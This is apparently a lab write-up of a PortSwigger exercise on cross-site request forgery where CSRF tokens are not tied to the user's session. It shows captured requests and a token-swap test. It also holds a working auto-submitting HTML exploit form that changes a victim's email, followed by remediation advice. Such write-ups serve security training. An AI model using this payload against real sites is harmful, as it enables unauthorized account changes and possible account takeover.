# CSRF Where Token Is Not Tied to User Session

**Difficulty:** Practitioner  
**Status:** Solved  
**Vulnerability:** Cross-Site Request Forgery (CSRF)

## 1. Vulnerability Overview

This lab demonstrates a CSRF vulnerability where the application uses CSRF tokens, but the tokens are not properly tied to the user's authenticated session.

A valid CSRF token generated for one user can also be used in another user's authenticated session.

This means an attacker can obtain a valid token from their own account and include it in a malicious HTML form. When another authenticated user visits the attacker's page, their browser submits the request using their own session cookie and the attacker's CSRF token.

The server accepts the request because it validates the token without verifying that it belongs to the current user's session.

## 2. Source & Sink Identification

**Vulnerable Endpoint:**

```http
POST /my-account/change-email
```

**Relevant Parameters:**

| Parameter | Purpose |
|---|---|
| `email` | New email address |
| `csrf` | CSRF protection token |
| `session` | Authenticated user session cookie |

**Vulnerable Sink:**

The email change functionality modifies the authenticated user's account information.

## 3. Vulnerable Request Analysis

I logged in to the application using two available accounts:

**Account 1 — Wiener**
```text
Username: wiener
Password: peter
```

**Account 2 — Carlos**
```text
Username: carlos
Password: montoya
```

First, I captured the email change request from Wiener's account using Caido.

### Original Wiener Request

```http
POST /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Cookie: session=WIENER_SESSION

email=test1%40gmail.com&csrf=WIENER_CSRF_TOKEN
```

The request contained a valid CSRF token generated while logged in as Wiener.

## 4. Cross-Session Token Testing

To investigate whether the CSRF token was tied to the authenticated session, I performed a cross-account token validation test.

### Step 1: Capture Wiener's Request

I captured the email change request from Wiener's account and sent it to Caido for further testing.

I saved the original request containing Wiener's session cookie and CSRF token.

### Step 2: Collect Carlos's CSRF Token

I logged out of Wiener and logged in to Carlos's account.

Then I performed an email change operation and captured the corresponding request using Caido.

I copied the CSRF token generated for Carlos.

### Step 3: Replace the Token

I returned to Wiener's original request and replaced Wiener's CSRF token with the token collected from Carlos.

**Modified Request:**

```http
POST /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Cookie: session=WIENER_SESSION

email=test2%40gmail.com&csrf=CARLOS_CSRF_TOKEN
```

Important observations:

- Wiener's session cookie remained unchanged.
- The email parameter was retained.
- Only the CSRF token was replaced with Carlos's token.

### Step 4: Send and Verify

I sent the modified request using Caido.

The server returned:

```http
HTTP/1.1 302 Found
```

After visiting Wiener's account page, I verified that the email address had successfully changed.

**Result:** Carlos's CSRF token was accepted within Wiener's authenticated session.

This confirmed that the CSRF token was not properly bound to the user's session.

## 5. Additional Observation: Single-Use Token Behavior

During further testing, I noticed another important behavior.

After successfully using Carlos's CSRF token in Wiener's request, I attempted to reuse the same token in another request.

The token was no longer accepted.

This suggests that the application invalidates or rotates a CSRF token after successful use.

### Observed Behavior

| Test | Result |
|---|---|
| Wiener session + Wiener token | Accepted |
| Wiener session + Carlos token | Accepted |
| Reuse of the previously accepted Carlos token | Not accepted |

### Important Security Concept

**A token not tied to a user session does not necessarily mean the token is reusable.**

These are two separate security properties:

- **Session Binding:** Determines whether a token belongs to a particular authenticated session.
- **Token Reusability:** Determines whether a token can be accepted more than once.

In this lab, cross-session token acceptance was demonstrated, while token reuse appeared to be restricted.

The observed behavior is consistent with single-use or token rotation functionality.

## 6. Proof of Concept (PoC)

After confirming the cross-session token validation issue, I created an HTML exploit on the PortSwigger Exploit Server.

I obtained a fresh, unused CSRF token from Wiener's account and included it in the malicious HTML form.

### Final Exploit HTML

```html
<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC</title>
</head>
<body>

    <h3>Standard CSRF PoC</h3>

    <form action="https://LAB-ID.web-security-academy.net/my-account/change-email"
          method="post">

        <input type="hidden"
               name="email"
               value="csrfattacker@gmail.com" />

        <input type="hidden"
               name="csrf"
               value="FRESH_WIENER_CSRF_TOKEN" />

        <input type="submit" value="Submit request" />

    </form>

    <script>
        history.pushState('', '', '/');
        document.forms[0].submit();
    </script>

</body>
</html>
```

**Note:** The actual lab URL and a fresh, unused Wiener CSRF token were used in the working exploit.

### Exploit Execution

1. Obtained a fresh CSRF token from Wiener's account.
2. Included the token in the malicious HTML form.
3. Hosted the HTML page on the PortSwigger Exploit Server.
4. Stored the exploit.
5. Clicked **Deliver to victim**.
6. The victim's browser submitted the POST request using the victim's authenticated session.
7. The server accepted Wiener's token in Carlos's session.
8. Carlos's email address was successfully changed.
9. The lab was marked as solved.

**Important:** Because the token appeared to be single-use, I used a fresh token for the final exploit instead of reusing the token consumed during my earlier testing.

## 7. Payload Breakdown

**Form Action:**

```html
<form action="TARGET_URL" method="post">
```

Sends a POST request to the vulnerable email change endpoint.

**Email Parameter:**

```html
<input type="hidden" name="email" value="csrfattacker@gmail.com">
```

Specifies the email address that will replace the victim's existing email address.

**CSRF Parameter:**

```html
<input type="hidden" name="csrf" value="FRESH_WIENER_CSRF_TOKEN">
```

Contains a valid token generated from the attacker's account.

**Automatic Form Submission:**

```javascript
document.forms[0].submit();
```

Automatically submits the form without requiring the victim to click the submit button.

**History API:**

```javascript
history.pushState('', '', '/');
```

Changes the URL displayed in the browser's address bar to `/` relative to the exploit server's origin.

It does not modify the form action or the target endpoint. It is not essential to the CSRF attack.

## 8. Attack Flow

```text
Attacker logs in as Wiener
          |
          v
Obtains a valid CSRF token
          |
          v
Creates malicious HTML form
          |
          v
Includes Wiener's CSRF token
          |
          v
Hosts exploit on Exploit Server
          |
          v
Carlos visits the exploit page
          |
          v
Browser submits POST request
          |
          v
Carlos's session + Wiener's token
          |
          v
Server accepts the token
          |
          v
Carlos's email address changes
          |
          v
CSRF successfully exploited
```

## 9. Impact

An attacker may be able to perform unauthorized account modifications against authenticated users.

Potential impacts include:

- Unauthorized email address changes.
- Modification of other sensitive account settings protected by the same flawed token validation mechanism.
- Potential account takeover if email changes affect account recovery or verification workflows.

The actual impact depends on the application's account recovery and email verification mechanisms.

## 10. Remediation

- Bind every CSRF token to the authenticated user's session.
- Reject tokens generated for another user's session.
- Validate the token against the current authenticated session on every state-changing request.
- Use cryptographically secure, unpredictable CSRF tokens.
- Implement token expiration and appropriate invalidation.
- Use `SameSite` cookies as an additional defense.
- Validate request origins where appropriate.

## 11. Key Learning Points

1. A CSRF token can exist without providing effective CSRF protection.
2. Token validation must verify that the token belongs to the current authenticated session.
3. Cross-account token substitution is an effective way to test session binding.
4. A token may be accepted across different sessions but still be single-use.
5. Token session binding and token reusability are separate security properties.
6. A successful HTTP 302 response alone does not prove a successful state change; verify the account state.
7. Use a fresh token when testing a potentially single-use CSRF implementation.

**Final Result:** Lab successfully solved by using a CSRF token obtained from Wiener's account to perform an unauthorized email change in Carlos's authenticated session.
